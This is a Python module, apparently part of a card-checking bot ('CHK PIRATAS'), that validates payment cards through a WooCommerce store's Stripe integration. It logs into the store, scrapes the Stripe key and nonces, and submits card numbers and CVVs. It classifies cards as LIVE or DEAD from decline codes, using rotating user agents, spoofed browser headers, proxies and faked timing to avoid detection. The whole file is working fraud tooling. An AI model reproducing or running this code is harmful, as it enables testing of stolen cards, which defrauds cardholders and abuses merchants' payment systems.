"""
Gate de Stripe — CHK PIRATAS  [requests + asyncio.to_thread]
Flujo:
  1. GET  /mein-konto/                    → nonce de login
  2. POST /mein-konto/                    → login WooCommerce
  3. GET  /mein-konto/payment-methods/    → warm-up sesión
  4. GET  /mein-konto/add-payment-method/ → PK + nonce AJAX (dinámicos)
  5. POST api.stripe.com/v1/payment_methods → PaymentMethod (pm_xxx)
  6. POST /wp-admin/admin-ajax.php         → confirmar SetupIntent → resultado

Migrado de httpx a requests.Session para evitar problemas de cookies.
La sesión requests.Session se cachea completa (con cookie jar viva).
"""
import asyncio
import json
import random
import re
import uuid

import requests

from app.core.config import settings
from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult

logger = get_logger("gates.stripe")

STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"
SEC_CH_UA     = '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"'

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
]


def _gen_guid() -> str:
    return str(uuid.uuid4()).replace("-", "") + str(random.randint(100000, 999999))


def _gen_session_id() -> str:
    return str(uuid.uuid4())


def _extract_nonce(html: str, name: str) -> str | None:
    for p in [
        r'name=["\']' + re.escape(name) + r'["\'](?:[^>]*?)value=["\']([^"\']+)["\']',
        r'value=["\']([^"\']+)["\'](?:[^>]*?)name=["\']' + re.escape(name) + r'["\']',
        r'["\']' + re.escape(name) + r'["\'\s]*:\s*["\']([^"\']+)["\']',
        r'data-' + re.escape(name) + r'=["\']([^"\']+)["\']',
    ]:
        m = re.search(p, html)
        if m:
            return m.group(1)
    return None


def _extract_stripe_pk(html: str) -> str | None:
    for pattern in [
        r'"key"\s*:\s*"(pk_live_[^"]+)"',
        r"'publishableKey'\s*:\s*'(pk_live_[^']+)'",
        r'data-publishable-key=["\']([^"\']+)["\']',
    ]:
        m = re.search(pattern, html)
        if m:
            return m.group(1)
    return None


def _extract_ajax_nonce(html: str) -> str | None:
    for var in ["wc_stripe_upe_params", "wc_stripe_params"]:
        m = re.search(rf'var {var}\s*=\s*({{.*?}});', html, re.DOTALL)
        if m:
            try:
                obj   = json.loads(m.group(1))
                nonce = obj.get("createAndConfirmSetupIntentNonce") or obj.get("nonce")
                if nonce:
                    return nonce
            except (json.JSONDecodeError, KeyError):
                pass
    return (
        _extract_nonce(html, "createAndConfirmSetupIntentNonce")
        or _extract_nonce(html, "_ajax_nonce")
    )


def _nav_headers(ua: str, referer: str) -> dict:
    return {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
        "cache-control": "max-age=0",
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": ua,
        "referer": referer,
    }


def _proxy_url() -> str | None:
    from app.services.proxy_manager import proxy_manager
    if not proxy_manager.is_loaded:
        return None
    p = proxy_manager.get_proxy()
    return p.url if p else None


# ─────────────────────────────────────────────────────────────────────────────
# Lógica sync (corre en thread via asyncio.to_thread)
# ─────────────────────────────────────────────────────────────────────────────

def _get_or_build_session(login_url, username, password, ua, proxy):
    """
    Devuelve la sesión cacheada vigente o construye una nueva.
    Usa threading.Lock para evitar logins concurrentes.
    """
    from app.modules.gates.stripe_gates.stripe_session import (
        get_cached_session, build_session, _login_lock,
    )

    sess = get_cached_session()
    if sess is not None:
        logger.debug(f"[Stripe] Sesión reutilizada (edad: {sess.age_str()})")
        return sess

    with _login_lock:
        # Doble check: otro thread puede haberla construido mientras esperábamos
        sess = get_cached_session()
        if sess is None:
            logger.info("[Stripe] Construyendo sesión nueva...")
            sess = build_session(
                login_url=login_url, username=username, password=password,
                ua=ua, proxy=proxy,
                nav_headers_fn=_nav_headers,
                extract_nonce_fn=_extract_nonce,
                extract_pk_fn=_extract_stripe_pk,
                extract_ajax_nonce_fn=_extract_ajax_nonce,
                gen_guid_fn=_gen_guid,
            )
    return sess


def _do_check_with_session(
    sess, cc: str, month: str, year_str: str, cvv: str,
    gate_name: str,
) -> tuple[CheckResult, bool]:
    """
    Ejecuta pasos 5 y 6 usando la requests.Session cacheada.
    Retorna (CheckResult, needs_retry).
    needs_retry=True → sesión inválida, hay que regenerar y reintentar.
    """
    from app.modules.gates.stripe_gates.stripe_session import invalidate_session

    # Reusar la requests.Session con su cookie jar intacta
    client = sess.session

    try:
        # ── PASO 5: POST Stripe payment_methods ───────────────────────────
        logger.debug("[Stripe] Paso 5: POST payment_methods")
        r5 = client.post(
            STRIPE_PM_URL,
            headers={
                "accept": "application/json",
                "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://js.stripe.com",
                "referer": "https://js.stripe.com/",
                "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-site", "user-agent": sess.ua,
            },
            data={
                "type": "card",
                "card[number]": cc, "card[cvc]": cvv,
                "card[exp_month]": month, "card[exp_year]": year_str,
                "allow_redisplay": "unspecified",
                "billing_details[address][country]": "CO",
                "payment_user_agent": "stripe.js/d68d8e2c5f; stripe-js-v3/d68d8e2c5f; payment-element; deferred-intent",
                "referrer": sess.base_url,
                "time_on_page": str(random.randint(40000, 90000)),
                "client_attribution_metadata[client_session_id]": _gen_session_id(),
                "client_attribution_metadata[merchant_integration_source]": "elements",
                "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
                "client_attribution_metadata[merchant_integration_version]": "2021",
                "client_attribution_metadata[payment_intent_creation_flow]": "deferred",
                "client_attribution_metadata[payment_method_selection_flow]": "merchant_specified",
                "guid": _gen_guid(), "muid": sess.muid, "sid": sess.sid,
                "key": sess.stripe_pk, "_stripe_version": "2024-06-20",
            },
            timeout=20,
        )
        stripe_json = r5.json()

        if "error" in stripe_json:
            err  = stripe_json["error"]
            code = err.get("code", "unknown")
            msg  = err.get("message", "Stripe error")
            LIVE_CODES = {
                "insufficient_funds", "incorrect_cvc", "card_velocity_exceeded",
                "transaction_not_allowed",
                "card_not_supported", "currency_not_supported",
            }
            return CheckResult(
                status="LIVE" if code in LIVE_CODES else "DEAD",
                message=f"{code}: {msg}",
                gate_name=gate_name, response_raw=json.dumps(stripe_json),
                cc_bin=cc[:6], error_code=code,
            ), False

        pm_id = stripe_json.get("id")
        if not pm_id:
            return CheckResult(
                status="ERROR", message="Stripe no devolvió PaymentMethod ID.",
                gate_name=gate_name, response_raw=json.dumps(stripe_json), cc_bin=cc[:6],
            ), False

        # ── PASO 6: POST admin-ajax → confirmar SetupIntent ───────────────
        logger.debug("[Stripe] Paso 6: POST admin-ajax")
        r6 = client.post(
            sess.ajax_url,
            headers={
                "accept": "*/*",
                "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": sess.base_url, "referer": sess.add_payment_url,
                "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin", "user-agent": sess.ua,
                "x-requested-with": "XMLHttpRequest",
            },
            data={
                "action": "wc_stripe_create_and_confirm_setup_intent",
                "wc-stripe-payment-method": pm_id,
                "wc-stripe-payment-type": "card",
                "_ajax_nonce": sess.ajax_nonce,
            },
            timeout=20,
        )

        try:
            final_json = r6.json()
        except Exception:
            final_json = {"raw": r6.text[:300]}

        # Sesión expirada por HTTP 401/403 → reintentar con sesión nueva
        if r6.status_code in (401, 403):
            logger.warning(f"[Stripe] HTTP {r6.status_code} — sesión inválida, se regenerará")
            invalidate_session()
            return CheckResult(
                status="ERROR", message=f"Sesión WC expirada (HTTP {r6.status_code}).",
                gate_name=gate_name, response_raw=f"HTTP {r6.status_code}", cc_bin=cc[:6],
            ), True

        if isinstance(final_json, dict):
            if final_json.get("success") is True:
                return CheckResult(
                    status="LIVE", message="Approved — Payment method added successfully.",
                    gate_name=gate_name, response_raw=json.dumps(final_json), cc_bin=cc[:6],
                ), False

            if final_json.get("success") is False:
                data     = final_json.get("data", {})
                err_obj  = data.get("error", {}) if isinstance(data, dict) else {}
                err_msg  = err_obj.get("message", str(data)[:120])
                err_code = err_obj.get("code", "")

                # Sesión expirada por mensaje WC → reintentar
                if any(kw in err_msg.lower() for kw in ["session", "nonce", "expired", "invalid"]):
                    logger.warning(f"[Stripe] Sesión inválida en respuesta WC: {err_msg[:80]}")
                    invalidate_session()
                    return CheckResult(
                        status="ERROR", message="Sesión WC expirada — regenerando.",
                        gate_name=gate_name, response_raw=err_msg, cc_bin=cc[:6],
                    ), True

                LIVE_WC = ["insufficient funds", "do not honor", "transaction not allowed",
                           "incorrect cvc", "security code is incorrect"]
                return CheckResult(
                    status="LIVE" if any(k in err_msg.lower() for k in LIVE_WC) else "DEAD",
                    message=err_msg, gate_name=gate_name,
                    response_raw=json.dumps(final_json), cc_bin=cc[:6], error_code=err_code,
                ), False

        return CheckResult(
            status="DEAD", message=f"Unexpected WC response: {str(final_json)[:120]}",
            gate_name=gate_name, response_raw=str(final_json)[:300], cc_bin=cc[:6],
        ), False

    except requests.exceptions.Timeout:
        return CheckResult(status="ERROR", message="Connection timeout.",
                           gate_name=gate_name, response_raw="Timeout", cc_bin=cc[:6]), False
    except requests.exceptions.RequestException as e:
        return CheckResult(status="ERROR", message=f"Network error: {str(e)[:100]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6]), False
    except Exception as e:
        logger.exception(f"[Stripe] Unexpected error: {e}")
        return CheckResult(status="ERROR", message=f"{type(e).__name__}: {str(e)[:80]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6]), False


def _sync_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    """Lógica completa sync — se llama desde asyncio.to_thread."""
    gate_name = "Stripe"
    login_url = settings.STRIPE_LOGIN_URL
    username  = settings.STRIPE_USERNAME
    password  = settings.STRIPE_PASSWORD

    if not all([login_url, username, password]):
        return CheckResult(
            status="ERROR",
            message="Gate Stripe no configurado: falta STRIPE_LOGIN_URL, STRIPE_USERNAME o STRIPE_PASSWORD.",
            gate_name=gate_name, response_raw="", cc_bin=cc[:6],
        )

    ua       = random.choice(USER_AGENTS)
    proxy    = _proxy_url()
    year_str = year[-2:] if len(year) == 4 else year

    # ── Intentos: 1 normal + 1 reintento si la sesión era inválida ────────
    result = None
    for attempt in range(2):
        sess = _get_or_build_session(login_url, username, password, ua, proxy)

        if sess is None:
            return CheckResult(
                status="ERROR", message="Login fallido. Verifica credenciales Stripe.",
                gate_name=gate_name, response_raw="session_build_failed", cc_bin=cc[:6],
            )

        result, needs_retry = _do_check_with_session(
            sess, cc, month, year_str, cvv, gate_name,
        )

        if not needs_retry:
            return result

        logger.info(f"[Stripe] Reintento automático #{attempt + 1} por sesión inválida…")

    return result


# ─────────────────────────────────────────────────────────────────────────────

class StripeGate(BaseGate):
    @property
    def name(self) -> str:
        return "Stripe"

    @property
    def command(self) -> str:
        return "st"

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await asyncio.to_thread(_sync_check, cc, month, year, cvv)
